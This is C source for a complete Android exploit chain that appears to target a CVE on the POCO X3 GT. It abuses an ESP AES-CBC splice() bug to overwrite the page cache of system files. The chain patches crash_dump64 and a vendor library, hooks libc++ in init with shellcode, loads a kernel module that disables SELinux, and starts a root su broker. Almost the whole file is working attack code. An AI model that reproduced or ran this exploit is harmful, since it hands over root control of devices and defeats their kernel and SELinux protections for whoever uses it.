/*
 * DirtyFrag exploit — CVE-2026-43284 for POCO X3 GT (chopin).
 *
 * Writes arbitrary data into any file's page cache using the AES-CBC ESP
 * decryption bug in splice(). The exploit chain:
 *   1. IpSecManager creates an AES-CBC ESP transform (done in Java, params here)
 *   2. Patch splicehelper into crash_dump64 page cache
 *   3. Patch dfroot.ko into a vendor_file .so via crash_dump bridge
 *   4. Hook libc++.so sentry ctor (fires in init uid=0 tid=1) with shellcode
 *   5. Create orphan process adopted by init -> triggers hook
 *   6. Shellcode loads kernel module -> SELinux disabled -> bootstrap runs
 *
 * SPDX-License-Identifier: GPL-2.0-only
 */
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdint.h>
#include <unistd.h>
#include <fcntl.h>
#include <errno.h>
#include <sched.h>
#include <sys/syscall.h>
#include <sys/types.h>
#include <sys/socket.h>
#include <sys/uio.h>
#include <sys/wait.h>
#include <sys/stat.h>
#include <netinet/in.h>
#include <arpa/inet.h>
#include "aes256.h"

/* crash_dump64 path — patched with splicehelper at runtime. */
static const char CRASH_DUMP_PATH[] = "/apex/com.android.runtime/bin/crash_dump64";

/* Pointer into shellcode data section where ko target path is written. */
static char *shellcodeKoTargetSlot;

/* IPSec transform parameters (set from Java via CLI args). */
static int      encapPort;
static int      senderPort;
static uint32_t espSpi;
static uint8_t  aesKey[32];
static uint32_t espSequence = 1;

/* Saved original bytes for cleanup/restore. */
struct PatchRestore {
    const char *libraryPath;
    uint64_t    trampolineAligned;
    uint8_t     trampolineOriginal[16];
    uint64_t    shellcodeOffset;
    uint32_t    shellcodePaddedSize;
    char        shellcodeOriginal[1024];
    int         isValid;
};

static struct PatchRestore libcxxRestore;

/* ---- Shellcode and splicehelper blob symbols (linked from assembly) ---- */

extern char libcxxStart[];
extern char libcxxData[];
extern uint32_t libcxxLen;
extern char libcxxFirstInstCopy[];
extern uint32_t libcxxKoTargetOff;

/* Single embedded .ko for 4.14.186 mt6893 (POCO X3 GT). */
asm(
    ".section .rodata\n"
    ".global dfrootKoStart\n.global dfrootKoEnd\n"
    "dfrootKoStart:\n.incbin \"ko/dfroot-chopin.ko\"\ndfrootKoEnd:\n"
);
extern char dfrootKoStart[], dfrootKoEnd[];

/* Splicehelper binary blob. */
asm(
    ".section .rodata\n"
    ".global splicehelperStart\n.global splicehelperEnd\n"
    "splicehelperStart:\n.incbin \"splicehelper\"\nsplicehelperEnd:\n"
);
extern char splicehelperStart[], splicehelperEnd[];

/* ---- ELF parser (defined in elf_parser.c) ---- */

int findHookTarget(const char *libraryPath, const char *symbolName,
                   uint64_t *hookOffset, uint64_t *payloadOffset,
                   uint32_t *firstInstruction, size_t shellcodeSize);

/* ---- AES-CBC IV computation ---- */

/**
 * Compute the IV that makes CBC decryption produce the desired content.
 *
 * IV = AES256_ECB_DEC(key, oldContent) XOR desired
 * When kernel CBC-decrypts: plaintext = AES_DEC(key, ciphertext) XOR IV
 *   = AES_DEC(key, oldContent) XOR (AES_DEC(key, oldContent) XOR desired) = desired
 *
 * Parameters:
 *     Mandatory:
 *         - oldContent (const uint8_t[16]): Current 16 bytes in the file's page cache.
 *         - desired (const uint8_t[16]): The 16 bytes we want to write.
 *         - computedIv (uint8_t[16]): Receives the computed IV.
 */
static void computeIv(const uint8_t oldContent[16], const uint8_t desired[16],
                      uint8_t computedIv[16]) {
    uint8_t decrypted[16];
    aes256EcbDecrypt(aesKey, oldContent, decrypted);
    for (int byteIndex = 0; byteIndex < 16; byteIndex++)
        computedIv[byteIndex] = decrypted[byteIndex] ^ desired[byteIndex];
}

/* ---- crash_dump bridge (vfork + exec splicehelper) ---- */

/**
 * Spawn crash_dump64 (which is now splicehelper in page cache) to perform
 * either a read or splice operation on a vendor file.
 *
 * Parameters:
 *     Mandatory:
 *         - fileOffset (off_t): Byte offset into the target file.
 *         - writeFd (int): File descriptor to dup2 onto targetFd in child.
 *         - targetFd (int): The fd number the child expects (0 for read, 1 for splice).
 *         - mode (const char *): "r" for read mode, NULL for splice mode.
 * Returns:
 *     int: waitpid status, or -1 on clone failure.
 */
static int spawnCrashDump(off_t fileOffset, int writeFd, int targetFd,
                          const char *mode) {
    char offsetString[24];
    snprintf(offsetString, sizeof(offsetString), "%ld", (long)fileOffset);

    int childPid = (int)syscall(__NR_clone, SIGCHLD | CLONE_VFORK | CLONE_VM, 0, 0, 0, 0);
    if (childPid < 0) {
        printf("vfork failed: %s\n", strerror(errno));
        return -1;
    }

    if (childPid == 0) {
        if (writeFd != targetFd && dup2(writeFd, targetFd) < 0)
            _exit(1);
        if (mode)
            execl(CRASH_DUMP_PATH, "crashdump64", offsetString,
                  shellcodeKoTargetSlot, mode, NULL);
        else
            execl(CRASH_DUMP_PATH, "crashdump64", offsetString,
                  shellcodeKoTargetSlot, NULL);
        _exit(1);
    }

    int waitStatus = -1;
    if (TEMP_FAILURE_RETRY(waitpid(childPid, &waitStatus, 0)) < 0) {
        printf("waitpid failed: %s\n", strerror(errno));
        return -1;
    }
    return waitStatus;
}

/**
 * Read 16 bytes from vendor file at offset using the crash_dump bridge.
 *
 * Parameters:
 *     Mandatory:
 *         - fileOffset (off_t): Byte offset to read from.
 *         - outputBuffer (uint8_t[16]): Receives the 16 bytes read.
 * Returns:
 *     int: 0 on success, -1 on failure.
 */
static int readVendorContent(off_t fileOffset, uint8_t outputBuffer[16]) {
    int readPipe[2];
    if (pipe(readPipe) < 0) {
        printf("pipe failed: %s\n", strerror(errno));
        return -1;
    }

    int waitStatus = spawnCrashDump(fileOffset, readPipe[1], 0, "r");
    close(readPipe[1]);

    int bytesRead = 0;
    if (waitStatus >= 0 && WIFEXITED(waitStatus) && WEXITSTATUS(waitStatus) == 0)
        bytesRead = (int)TEMP_FAILURE_RETRY(read(readPipe[0], outputBuffer, 16));

    close(readPipe[0]);

    if (waitStatus < 0) return -1;
    if (bytesRead != 16) {
        if (WIFEXITED(waitStatus)) {
            static const char *const EXIT_MEANINGS[] = {
                [0] = "success",
                [1] = "open vendor file failed or read returned < 16 bytes",
                [2] = "write to pipe returned < 16 bytes",
                [3] = "OUT_FD is not a pipe (fd sanitized by SELinux domain transition?)",
            };
            int exitCode = WEXITSTATUS(waitStatus);
            const char *meaning = (exitCode < 4) ? EXIT_MEANINGS[exitCode] : "unknown";
            printf("readVendor at 0x%lx got %d bytes: %s\n",
                   (long)fileOffset, bytesRead, meaning);
        } else if (WIFSIGNALED(waitStatus)) {
            printf("readVendor at 0x%lx got %d bytes: signal %d\n",
                   (long)fileOffset, bytesRead, WTERMSIG(waitStatus));
        }
        return -1;
    }
    return 0;
}

/* ---- CBC page-cache write primitive ---- */

/**
 * Send one 40-byte ESP packet: SPI(4) + Seq(4) + IV(16) + ciphertext(16).
 * The kernel decrypts the ciphertext (which is the file's own page) with
 * our crafted IV, producing the desired content in the page cache.
 *
 * Parameters:
 *     Mandatory:
 *         - pipeReadFd (int): Read end of the splice pipe.
 *         - pipeWriteFd (int): Write end of the splice pipe.
 *         - sendSocket (int): Connected UDP socket to the ESP encap port.
 *         - fileFd (int): Opened file fd (for direct splice, -1 if using helper).
 *         - fileOffset (off_t): Offset of the 16-byte block in the file.
 *         - initVector (const uint8_t[16]): The crafted IV.
 *         - useHelper (int): 1 to use crash_dump bridge, 0 for direct splice.
 * Returns:
 *     int: 0 on success, -1 on failure.
 */
static int doOneCbcWrite(int pipeReadFd, int pipeWriteFd, int sendSocket,
                         int fileFd, off_t fileOffset,
                         const uint8_t initVector[16], int useHelper) {
    uint8_t espHeader[24];
    *(uint32_t *)(espHeader + 0) = htonl(espSpi);
    *(uint32_t *)(espHeader + 4) = htonl(espSequence++);
    memcpy(espHeader + 8, initVector, 16);

    struct iovec headerIov = { .iov_base = espHeader, .iov_len = 24 };
    if (vmsplice(pipeWriteFd, &headerIov, 1, SPLICE_F_GIFT) != 24) {
        printf("vmsplice header failed: %s\n", strerror(errno));
        return -1;
    }

    if (useHelper) {
        int helperStatus = spawnCrashDump(fileOffset, pipeWriteFd, 1, NULL);
        if (helperStatus < 0) return -1;
        if (!(WIFEXITED(helperStatus) && WEXITSTATUS(helperStatus) == 0)) {
            printf("splice helper failed status=0x%x\n", helperStatus);
            return -1;
        }
    } else {
        off_t spliceOffset = fileOffset;
        if (splice(fileFd, &spliceOffset, pipeWriteFd, NULL, 16, SPLICE_F_MOVE) != 16) {
            printf("splice file failed: %s\n", strerror(errno));
            return -1;
        }
    }

    ssize_t sentBytes = splice(pipeReadFd, NULL, sendSocket, NULL, 40, 0);
    if (sentBytes != 40) {
        printf("splice pipe->udp: %zd expected 40\n", sentBytes);
        return -1;
    }
    return 0;
}

/**
 * Patch len bytes of payload into a file's page cache at the given offset.
 * Writes in 16-byte CBC blocks. len must be a multiple of 16.
 *
 * Parameters:
 *     Mandatory:
 *         - filePath (const char *): Path to the target file.
 *         - payload (const char *): Data to write.
 *         - payloadLength (size_t): Must be a multiple of 16.
 *         - fileOffset (size_t): Starting offset in the file.
 *         - useHelper (int): 1 for vendor files (via crash_dump), 0 for system files.
 * Returns:
 *     int: 0 on success, -1 on failure.
 */
static int patchFileCbc(const char *filePath, const char *payload,
                        size_t payloadLength, size_t fileOffset, int useHelper) {
    if (payloadLength % 16 != 0) {
        printf("patchFileCbc: len=%zu not multiple of 16\n", payloadLength);
        return -1;
    }

    int sendSocket = socket(AF_INET, SOCK_DGRAM, 0);
    if (sendSocket < 0) {
        printf("socket failed: %s\n", strerror(errno));
        return -1;
    }

    int reuseFlag = 1;
    setsockopt(sendSocket, SOL_SOCKET, SO_REUSEADDR, &reuseFlag, sizeof(reuseFlag));

    struct sockaddr_in sourceAddr = {
        .sin_family = AF_INET,
        .sin_port   = htons((uint16_t)senderPort),
        .sin_addr   = { .s_addr = htonl(INADDR_LOOPBACK) },
    };
    if (bind(sendSocket, (struct sockaddr *)&sourceAddr, sizeof(sourceAddr)) < 0) {
        printf("bind sender port %d failed: %s\n", senderPort, strerror(errno));
        close(sendSocket);
        return -1;
    }

    struct sockaddr_in destAddr = {
        .sin_family = AF_INET,
        .sin_port   = htons((uint16_t)encapPort),
        .sin_addr   = { .s_addr = htonl(INADDR_LOOPBACK) },
    };
    if (connect(sendSocket, (struct sockaddr *)&destAddr, sizeof(destAddr)) < 0) {
        printf("connect failed: %s\n", strerror(errno));
        close(sendSocket);
        return -1;
    }

    int fileFd = -1;
    if (!useHelper) {
        fileFd = open(filePath, O_RDONLY);
        if (fileFd < 0) {
            printf("open %s failed: %s\n", filePath, strerror(errno));
            close(sendSocket);
            return -1;
        }
    }

    int pipeFds[2];
    if (pipe(pipeFds) < 0) {
        printf("pipe failed: %s\n", strerror(errno));
        if (!useHelper) close(fileFd);
        close(sendSocket);
        return -1;
    }

    int result = 0;
    for (size_t blockIndex = 0; blockIndex < payloadLength / 16; blockIndex++) {
        off_t blockOffset = (off_t)(fileOffset + blockIndex * 16);
        uint8_t oldContent[16] = {0};

        if (useHelper) {
            if (readVendorContent(blockOffset, oldContent) < 0) {
                result = -1;
                break;
            }
        } else {
            if (pread(fileFd, oldContent, 16, blockOffset) != 16) {
                printf("pread at 0x%lx failed: %s\n", (long)blockOffset, strerror(errno));
                result = -1;
                break;
            }
        }

        uint8_t desiredContent[16] = {0};
        memcpy(desiredContent, payload + blockIndex * 16, 16);

        uint8_t initVector[16];
        computeIv(oldContent, desiredContent, initVector);

        if (doOneCbcWrite(pipeFds[0], pipeFds[1], sendSocket, fileFd,
                          blockOffset, initVector, useHelper) < 0) {
            printf("write #%zu at 0x%lx failed\n", blockIndex, (long)blockOffset);
            result = -1;
            break;
        }
    }

    close(pipeFds[0]);
    close(pipeFds[1]);
    if (!useHelper) close(fileFd);
    close(sendSocket);

    if (result == 0)
        printf("patched %zu bytes to %s+0x%zx\n", payloadLength, filePath, fileOffset);

    return result;
}

/* ---- Utility ---- */

/**
 * Pad data to a multiple of 16 bytes in a heap buffer. Caller must free().
 */
static char *padTo16(const char *data, size_t dataLength, size_t *paddedLength) {
    size_t padded = (dataLength + 15) & ~(size_t)15;
    char *buffer = calloc(1, padded);
    if (buffer) memcpy(buffer, data, dataLength);
    *paddedLength = padded;
    return buffer;
}

/* ---- Exploit stages ---- */

/**
 * Stage 1: Write splicehelper into crash_dump64's page cache.
 */
static int patchHelper(void) {
    size_t paddedLength;
    char *paddedBuffer = padTo16(splicehelperStart,
                                (size_t)(splicehelperEnd - splicehelperStart),
                                &paddedLength);
    if (!paddedBuffer) {
        printf("patch: crash_dump64 - padTo16 alloc failed\n");
        return -1;
    }

    printf("patch: crash_dump64 <- splicehelper (%zu bytes)\n", paddedLength);
    int patchResult = patchFileCbc(CRASH_DUMP_PATH, paddedBuffer, paddedLength, 0, 0);
    if (patchResult) {
        free(paddedBuffer);
        printf("patch: crash_dump64 patch failed: %d\n", patchResult);
        return patchResult;
    }

    uint8_t verifyBuffer[16];
    int verifyFd = open(CRASH_DUMP_PATH, O_RDONLY);
    if (verifyFd >= 0) {
        ssize_t bytesRead = pread(verifyFd, verifyBuffer, 16, 16);
        close(verifyFd);
        if (bytesRead == 16 && memcmp(verifyBuffer, paddedBuffer + 16, 16) != 0) {
            printf("patch: crash_dump64 verification failed\n");
            printf("patch: DEVICE NOT VULNERABLE\n");
            free(paddedBuffer);
            return -1;
        }
    }
    free(paddedBuffer);
    return 0;
}

/**
 * Stage 2: Write dfroot.ko into the vendor file via crash_dump bridge.
 * Single module for POCO X3 GT kernel 4.14.186 (no KMI selection needed).
 */
static int patchKernelModule(void) {
    size_t koSize = (size_t)(dfrootKoEnd - dfrootKoStart);
    if (koSize == 0) {
        printf("embedded ko is empty — build lkm/dfroot.ko first\n");
        return 1;
    }
    if (koSize < 128) {
        printf("embedded ko is too small (%zu bytes) — rebuild lkm/dfroot.ko\n", koSize);
        printf("see lkm/Makefile for cross-compilation instructions\n");
        return 1;
    }

    size_t paddedLength;
    char *paddedBuffer = padTo16(dfrootKoStart, koSize, &paddedLength);
    if (!paddedBuffer) {
        printf("patch: %s - padTo16 alloc failed\n", shellcodeKoTargetSlot);
        return -1;
    }

    printf("patch: %s <- dfroot.ko (%zu bytes)\n", shellcodeKoTargetSlot, paddedLength);
    int patchResult = patchFileCbc(shellcodeKoTargetSlot, paddedBuffer, paddedLength, 0, 1);
    free(paddedBuffer);

    if (patchResult)
        printf("patch: %s patch failed: %d\n", shellcodeKoTargetSlot, patchResult);

    return patchResult;
}

/**
 * Stage 3: Install shellcode + trampoline in a shared library so the hook
 * fires when init processes an orphaned child.
 */
static int patchHookInLibrary(const char *libraryPath, const char *symbolName,
                              char *shellcodeData, uint32_t shellcodeLength,
                              char *shellcodeEntry, char *firstInstructionCopy,
                              struct PatchRestore *restore) {
    const uint32_t BRANCH_OPCODE = 0x14000000;
    uint32_t entryDelta = (uint32_t)(shellcodeEntry - shellcodeData);

    size_t paddedLength;
    char *paddedBuffer = padTo16(shellcodeData, shellcodeLength, &paddedLength);
    if (!paddedBuffer) {
        printf("patch: %s - padTo16 alloc failed\n", libraryPath);
        return -1;
    }

    if (paddedLength > sizeof(restore->shellcodeOriginal)) {
        printf("shellcode too large to save (%zu)\n", paddedLength);
        free(paddedBuffer);
        return -1;
    }

    uint64_t hookOffset, shellcodeFileOffset;
    uint32_t firstInstruction;
    printf("Finding symbol offsets for %s:\n", libraryPath);
    if (findHookTarget(libraryPath, symbolName, &hookOffset,
                       &shellcodeFileOffset, &firstInstruction, paddedLength)) {
        printf("failed to find offsets for %s\n", libraryPath);
        free(paddedBuffer);
        return 1;
    }
    printf("Found: hook=0x%lx shellcode=0x%lx len=%u\n",
           hookOffset, shellcodeFileOffset, shellcodeLength);

    uint32_t hookBranch = BRANCH_OPCODE |
        (((shellcodeFileOffset + entryDelta - hookOffset) >> 2) & 0x3ffffff);

    if (firstInstruction == hookBranch) {
        printf("%s already patched\n", libraryPath);
        free(paddedBuffer);
        return 0;
    }

    uint32_t jumpBack = BRANCH_OPCODE |
        (((hookOffset + 4) - (shellcodeFileOffset + shellcodeLength - 4)) >> 2 & 0x3ffffff);
    *(uint32_t *)&paddedBuffer[shellcodeLength - 4] = jumpBack;
    *(uint32_t *)&paddedBuffer[firstInstructionCopy - shellcodeData] = firstInstruction;

    uint64_t trampolineAligned = hookOffset & ~(uint64_t)15;
    int libraryFd = open(libraryPath, O_RDONLY);
    if (libraryFd < 0) {
        printf("open %s failed: %s\n", libraryPath, strerror(errno));
        free(paddedBuffer);
        return -1;
    }

    int savedOk =
        pread(libraryFd, restore->shellcodeOriginal, paddedLength,
              (off_t)shellcodeFileOffset) == (ssize_t)paddedLength &&
        pread(libraryFd, restore->trampolineOriginal, 16,
              (off_t)trampolineAligned) == 16;
    close(libraryFd);

    if (!savedOk) {
        printf("pread %s save failed\n", libraryPath);
        free(paddedBuffer);
        return -1;
    }

    restore->libraryPath         = libraryPath;
    restore->shellcodeOffset     = shellcodeFileOffset;
    restore->shellcodePaddedSize = (uint32_t)paddedLength;
    restore->trampolineAligned   = trampolineAligned;
    restore->isValid             = 1;

    printf("patch: %s <- shellcode (%zu bytes)\n", libraryPath, paddedLength);
    int shellResult = patchFileCbc(libraryPath, paddedBuffer, paddedLength,
                                   shellcodeFileOffset, 0);
    free(paddedBuffer);
    if (shellResult) {
        printf("patch: %s shellcode patch failed: %d\n", libraryPath, shellResult);
        return shellResult;
    }

    int hookPosition = (int)(hookOffset & 15);
    uint8_t trampolineBlock[16];
    memcpy(trampolineBlock, restore->trampolineOriginal, 16);
    memcpy(&trampolineBlock[hookPosition], &hookBranch, 4);

    printf("patch: %s <- trampoline (16 bytes)\n", libraryPath);
    int trampolineResult = patchFileCbc(libraryPath, (char *)trampolineBlock, 16,
                                         (size_t)trampolineAligned, 0);
    if (trampolineResult)
        printf("patch: %s trampoline patch failed: %d\n", libraryPath, trampolineResult);

    return trampolineResult;
}

/**
 * Create a double-fork orphan that is adopted by init, triggering the hook.
 */
static int createOrphanProcess(void) {
    printf("Triggering hook...\n");
    for (int attempt = 0; attempt < 3; attempt++) {
        int childPid = fork();
        if (childPid < 0) {
            printf("Failed to create orphan (attempt %d): %s\n",
                   attempt + 1, strerror(errno));
            continue;
        }
        if (childPid == 0) {
            int grandchildPid = fork();
            if (grandchildPid == 0) {
                usleep(300000 * (unsigned)(1 + attempt));
                _exit(0);
            }
            _exit(0);
        }
        TEMP_FAILURE_RETRY(waitpid(childPid, NULL, 0));
    }
    return 0;
}

/**
 * Select a vendor_file .so that can hold the embedded ko and is readable
 * through the crash_dump bridge. vendor_modprobe only has module_load
 * permission on vendor_file, and untrusted_app cannot stat or open
 * vendor_file directly, so candidates are probed via readVendorContent()
 * (crash_dump domain) at the last 16-byte block the ko needs.
 *
 * Parameters:
 *     Mandatory:
 *         - None.
 * Returns:
 *     const char *: Selected path stored in shellcodeKoTargetSlot, or NULL.
 */
static const char *selectKoTarget(void) {
    static const char *const CANDIDATES[] = {
        "/vendor/lib64/libstagefright_bufferpool@2.0.1.so",
        "/vendor/lib64/libstagefright_soft_ac4dec.so",
        "/vendor/lib64/libstagefright_soft_ddpdec.so",
        "/vendor/lib64/libbinderdebug.so",
        "/vendor/lib64/libstagefrighthw.so",
    };

    size_t koSize = (size_t)(dfrootKoEnd - dfrootKoStart);
    if (koSize == 0) return NULL;

    uint8_t probe[16];
    for (size_t candidateIndex = 0;
         candidateIndex < sizeof(CANDIDATES) / sizeof(CANDIDATES[0]);
         candidateIndex++) {
        strncpy(shellcodeKoTargetSlot, CANDIDATES[candidateIndex], 63);
        shellcodeKoTargetSlot[63] = '\0';
        if (readVendorContent((off_t)(koSize - 16), probe) != 0)
            continue;

        printf("ko_target: %s (vendor_file, fits %zu bytes)\n",
               CANDIDATES[candidateIndex], koSize);
        return CANDIDATES[candidateIndex];
    }

    printf("ERROR: no vendor_file ko target fits %zu bytes\n", koSize);
    return NULL;
}

static int hexToBytes(const char *hexString, uint8_t *outputBytes, size_t byteCount) {
    if (strlen(hexString) != byteCount * 2) return -1;
    for (size_t byteIndex = 0; byteIndex < byteCount; byteIndex++) {
        unsigned int parsedByte;
        if (sscanf(hexString + byteIndex * 2, "%2x", &parsedByte) != 1) return -1;
        outputBytes[byteIndex] = (uint8_t)parsedByte;
    }
    return 0;
}

static void printUsage(const char *programName) {
    fprintf(stderr,
            "usage: %s --encap-port N --sender-port N --spi N --aes-key HEX\n",
            programName);
}

/**
 * Restore the original bytes for any patched library on cleanup.
 */
static void cleanupPatches(void) {
    if (!libcxxRestore.isValid) return;
    printf("\n=== cleanup ===\n");
    printf("restoring trampoline in %s\n", libcxxRestore.libraryPath);
    patchFileCbc(libcxxRestore.libraryPath,
                 (char *)libcxxRestore.trampolineOriginal, 16,
                 (size_t)libcxxRestore.trampolineAligned, 0);
    printf("restoring shellcode in %s\n", libcxxRestore.libraryPath);
    patchFileCbc(libcxxRestore.libraryPath,
                 libcxxRestore.shellcodeOriginal,
                 libcxxRestore.shellcodePaddedSize,
                 (size_t)libcxxRestore.shellcodeOffset, 0);
}

/**
 * Parse CLI arguments (from Java via ProcessBuilder) and set global state.
 */
static int setupFromArgs(int argc, char **argv) {
    int parsedEncapPort = 0, parsedSenderPort = 0;
    uint32_t parsedSpi = 0;
    uint8_t parsedKey[32];
    int hasKey = 0;

    for (int argIndex = 1; argIndex < argc; argIndex++) {
        const char *currentArg = argv[argIndex];
        if (!strcmp(currentArg, "--encap-port") && argIndex + 1 < argc)
            parsedEncapPort = atoi(argv[++argIndex]);
        else if (!strcmp(currentArg, "--sender-port") && argIndex + 1 < argc)
            parsedSenderPort = atoi(argv[++argIndex]);
        else if (!strcmp(currentArg, "--spi") && argIndex + 1 < argc)
            parsedSpi = (uint32_t)strtoul(argv[++argIndex], NULL, 0);
        else if (!strcmp(currentArg, "--aes-key") && argIndex + 1 < argc)
            hasKey = hexToBytes(argv[++argIndex], parsedKey, sizeof(parsedKey)) == 0;
        else {
            printUsage(argv[0]);
            return 2;
        }
    }

    if (!parsedEncapPort || !parsedSenderPort || !parsedSpi || !hasKey) {
        printUsage(argv[0]);
        return 2;
    }
    if (parsedEncapPort < 1 || parsedEncapPort > 65535 ||
        parsedSenderPort < 1 || parsedSenderPort > 65535) {
        fprintf(stderr, "invalid port number\n");
        return 2;
    }

    encapPort   = parsedEncapPort;
    senderPort  = parsedSenderPort;
    espSpi      = parsedSpi;
    espSequence = 1;
    memcpy(aesKey, parsedKey, 32);

    shellcodeKoTargetSlot = libcxxData + libcxxKoTargetOff;

    printf("=== setup ===\n");
    printf("encap port: %d\n", parsedEncapPort);
    printf("spi: 0x%x\n", parsedSpi);
    return 0;
}

/**
 * Run the full exploit chain.
 */
static int runExploit(void) {
    printf("\n=== exploit (patching files) ===\n");

    int exitCode = 3;
    if (patchHelper()) goto done;
    if (!selectKoTarget()) goto done;
    if (patchKernelModule()) goto done;

    int hookResult = patchHookInLibrary(
        "/system/lib64/libc++.so",
        "_ZNSt3__113basic_ostreamIcNS_11char_traitsIcEEE6sentryC1ERS3_",
        libcxxData, libcxxLen, libcxxStart, libcxxFirstInstCopy, &libcxxRestore);

    if (hookResult == 1)
        hookResult = patchHookInLibrary(
            "/system/lib64/libbase.so",
            "_ZN7android4base10LogMessageD1Ev",
            libcxxData, libcxxLen, libcxxStart, libcxxFirstInstCopy, &libcxxRestore);

    if (hookResult) goto done;

    exitCode = 2;
    usleep(500000);

    printf("\n=== init ===\n");
    createOrphanProcess();

    static const struct {
        const char *markerPath;
        const char *message;
        int         exitCode;
    } PROGRESS_MARKERS[] = {
        { "/dev/df",    "libc++: loading custom module",                    -1 },
        { "/dev/dfm0",  "kernel module: launching bootstrap",               -1 },
        { "/dev/dfm1",  "bootstrap: reading app preferences file",         -1 },
        { "/dev/dfm2",  "bootstrap: cloning zygote env",                    -1 },
        { "/dev/dfmw0", "bootstrap: WARNING - clone zygote env failed",     -1 },
        { "/dev/dfm3",  "bootstrap: setting partitions ro",                 -1 },
        { "/dev/dfmw1", "bootstrap: WARNING - set partitions ro failed",    -1 },
        { "/dev/dfm4",  "bootstrap: disabling ksu modules",                 -1 },
        { "/dev/dfme1", "bootstrap: ERROR - disable modules failed",         1 },
        { "/dev/dfm5",  "bootstrap: starting DirtyFrag su broker",           -1 },
        { "/dev/dfm6",  "DirtyFrag su broker: SUCCESS",                       0 },
        { "/dev/dfme2", "DirtyFrag su broker: ERROR - startup failed",        1 },
    };
    int markerCount = (int)(sizeof(PROGRESS_MARKERS) / sizeof(PROGRESS_MARKERS[0]));
    int markerSeen[sizeof(PROGRESS_MARKERS) / sizeof(PROGRESS_MARKERS[0])];
    memset(markerSeen, 0, sizeof(markerSeen));

    for (int elapsedMs = 0; elapsedMs < 10000; elapsedMs += 10) {
        usleep(10000);
        for (int markerIndex = 0; markerIndex < markerCount; markerIndex++) {
            if (!markerSeen[markerIndex] &&
                access(PROGRESS_MARKERS[markerIndex].markerPath, F_OK) == 0) {
                markerSeen[markerIndex] = 1;
                printf("%s\n", PROGRESS_MARKERS[markerIndex].message);
                if (PROGRESS_MARKERS[markerIndex].exitCode >= 0) {
                    exitCode = PROGRESS_MARKERS[markerIndex].exitCode;
                    goto done;
                }
            }
        }
    }
    printf("timeout: ERROR - check logcat & dmesg\n");

done:
    if (exitCode == 3) printf("patch: ERROR - failed to patch files\n");
    return exitCode;
}

int main(int argc, char **argv) {
    setvbuf(stdout, NULL, _IONBF, 0);
    if (setupFromArgs(argc, argv) != 0) return 2;
    int exitCode = runExploit();
    cleanupPatches();
    return exitCode;
}
